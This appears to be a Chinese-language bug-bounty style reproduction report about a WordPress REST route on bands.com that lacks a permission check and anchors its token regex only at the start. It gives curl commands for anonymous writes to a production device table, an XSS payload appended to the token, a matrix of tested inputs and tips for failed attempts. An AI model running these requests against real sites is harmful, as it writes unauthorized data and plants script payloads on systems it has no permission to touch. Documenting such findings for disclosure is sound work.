# bands.com /wp-json/bands/v1/register-device 匿名非预期写入设备记录

- 目标：`https://bands.com`（WordPress VIP + Bands Video child theme）
- 入口：`POST /wp-json/bands/v1/register-device`
- 归类：unauthorized（自定义 REST 路由缺 permission_callback + 参数校验不严）
- 严重度：low（匿名写 + 潜在二次存储型 output encoding validation 载体；当前无回显/无读取路由）

## 1. 前置条件

- 目标为 WordPress，`/wp-json/` 未被禁用，索引里存在自研命名空间 `bands/v1`。
- 无需任何账号 / Cookie / X-WP-Nonce，只需能访问目标。
- 请求节奏控制：每批 ≤2 条、间隔 ≥4s，避免往生产设备表灌太多垃圾记录。

## 2. 指纹与路由确认

```bash
curl -sS 'https://bands.com/wp-json/' | jq -r '.namespaces[]' | grep -i '^bands/'
curl -sS 'https://bands.com/wp-json/bands/v1' | jq '.routes | keys[]'
```

看到 `bands/v1/register-device` 且 methods 含 POST 即继续。

## 3. 匿名写入（核心请求）

```bash
TOKEN=$(printf 'i28697-r8' | sha256sum | cut -d' ' -f1)   # 64 位 hex 占位，非真实凭据

curl -sS -i -X POST 'https://bands.com/wp-json/bands/v1/register-device' \
  -H 'Content-Type: application/json' \
  --data "{\"platform\":\"ios\",\"token\":\"$TOKEN\"}"
```

**判据**

```
HTTP/2 200
content-type: application/json; charset=UTF-8
content-length: 16

{"success":true}
```

→ 匿名（无 Cookie、无 nonce）即写入成功，permission_callback 形同虚设。

## 4. token 正则只锚定开头（尾部可带 HTML）

```bash
curl -sS -i -X POST 'https://bands.com/wp-json/bands/v1/register-device' \
  -H 'Content-Type: application/json' \
  --data "{\"platform\":\"ios\",\"token\":\"$TOKEN<img src=x onerror=alert(1)>\"}"
# → HTTP/2 200 {"success":true}
```

服务端校验等价于 `^[0-9a-f]{64,}`（或 `preg_match('/^[a-f0-9]{64}/')`），没有 `$` 结尾锚定，因此任意后缀随记录入库。
**注意**：这只证明「数据入库未被拒」，并不证明前端/后台会原样渲染 —— 响应零回显、无读取路由，二次 XSS 需另行在后台设备列表/日志页验证。

## 5. 参数校验边界（实测矩阵）

| 输入 | 结果 |
|---|---|
| platform=ios，token=64 位 hex | 200 `{"success":true}` |
| platform=ios，token=64hex+`"0"`（65 位） | 200 |
| platform=ios，token=63 位 hex | 400 `bands_invalid_token` |
| platform=ios，token=`"g"*64` | 400 `bands_invalid_token` |
| platform=ios，token=`"xyz"`+64hex | 400 `bands_invalid_token`（开头锚定） |
| platform=ios，token=5000×`"A"` | 400（有长度上限） |
| platform=ios，token=[...]（数组） | 400 `bands_invalid_token` |
| 缺 token | 400 `rest_missing_callback_param(params:["token"])` |
| platform=web / android / app，token 合法 | 400 `bands_invalid_platform`（白名单仅 ios） |
| platform=web + 非法 token | 400 `bands_invalid_token` ⇒ **token 校验先于 platform** |
| `application/x-www-form-urlencoded` `platform=ios&token=…` | 200（不以 JSON 为限） |
| 带垃圾 `wordpress_logged_in_...=garbage\|0\|x` | 200（不校验身份） |
| 主动带错误 `X-WP-Nonce: deadbeef99` | 403 `rest_cookie_invalid_nonce`（WP 核心通用 CSRF 校验，不代表该路由要求 nonce） |
| 同一 token 重复注册 | 200（幂等，无「已存在」报错，不构成 token oracle） |

## 6. 阴性面（别重复投入）

```
GET    /wp-json/bands/v1/register-device   → 404 rest_no_route
DELETE /wp-json/bands/v1/register-device   → 404 rest_no_route
GET    /wp-json/bands/v1/devices           → 404 rest_no_route
GET    /wp-json/bands/v1/device            → 404 rest_no_route
GET    /wp-json/bands/v1/register-device/1 → 404 rest_no_route
```

- 无匿名可读路由 ⇒ 无法读取他人设备记录，无 IDOR，无法用他人 token 反查/绑定账号。
- 无匿名可删路由 ⇒ 无法自助清理写入记录。
- 响应恒为 `{"success":true}`，不回显 token、不返回 device id、不下发会话 ⇒ 不构成会话接管或反射型输出点。

## 7. 清理

无匿名 DELETE。需命中管理员后按 token 前缀（如 `'9e0dded9%'`）在数据库层删除；表名未知，需先定位插件/主题建表逻辑（`$wpdb->prefix` + 自定义表名）。若无法清理，按惰性垃圾记录处置。

## 8. 失败时的常见原因

- **404 rest_no_route**：命名空间/版本猜错（`bands/v1` vs `bands-v1` vs `bandsv1`），或路由只在 www 子域/仅 GET 注册 —— 先看 `/wp-json/` 索引原文。
- **401 rest_forbidden**：说明该路由其实有 permission_callback（与本站不同），需换签名/nonce/身份。
- **403 rest_cookie_invalid_nonce**：你主动带了错误的 X-WP-Nonce；去掉 nonce 头重试，若变为 200 才是无门。
- **400 rest_missing_callback_param**：缺参数不等于鉴权通过（WP 先校验 schema 后跑 permission_callback），必须补齐合法参数再判。
- **500 / 空响应**：平台代理偶发 CONNECT 空回包，重试一次即可。
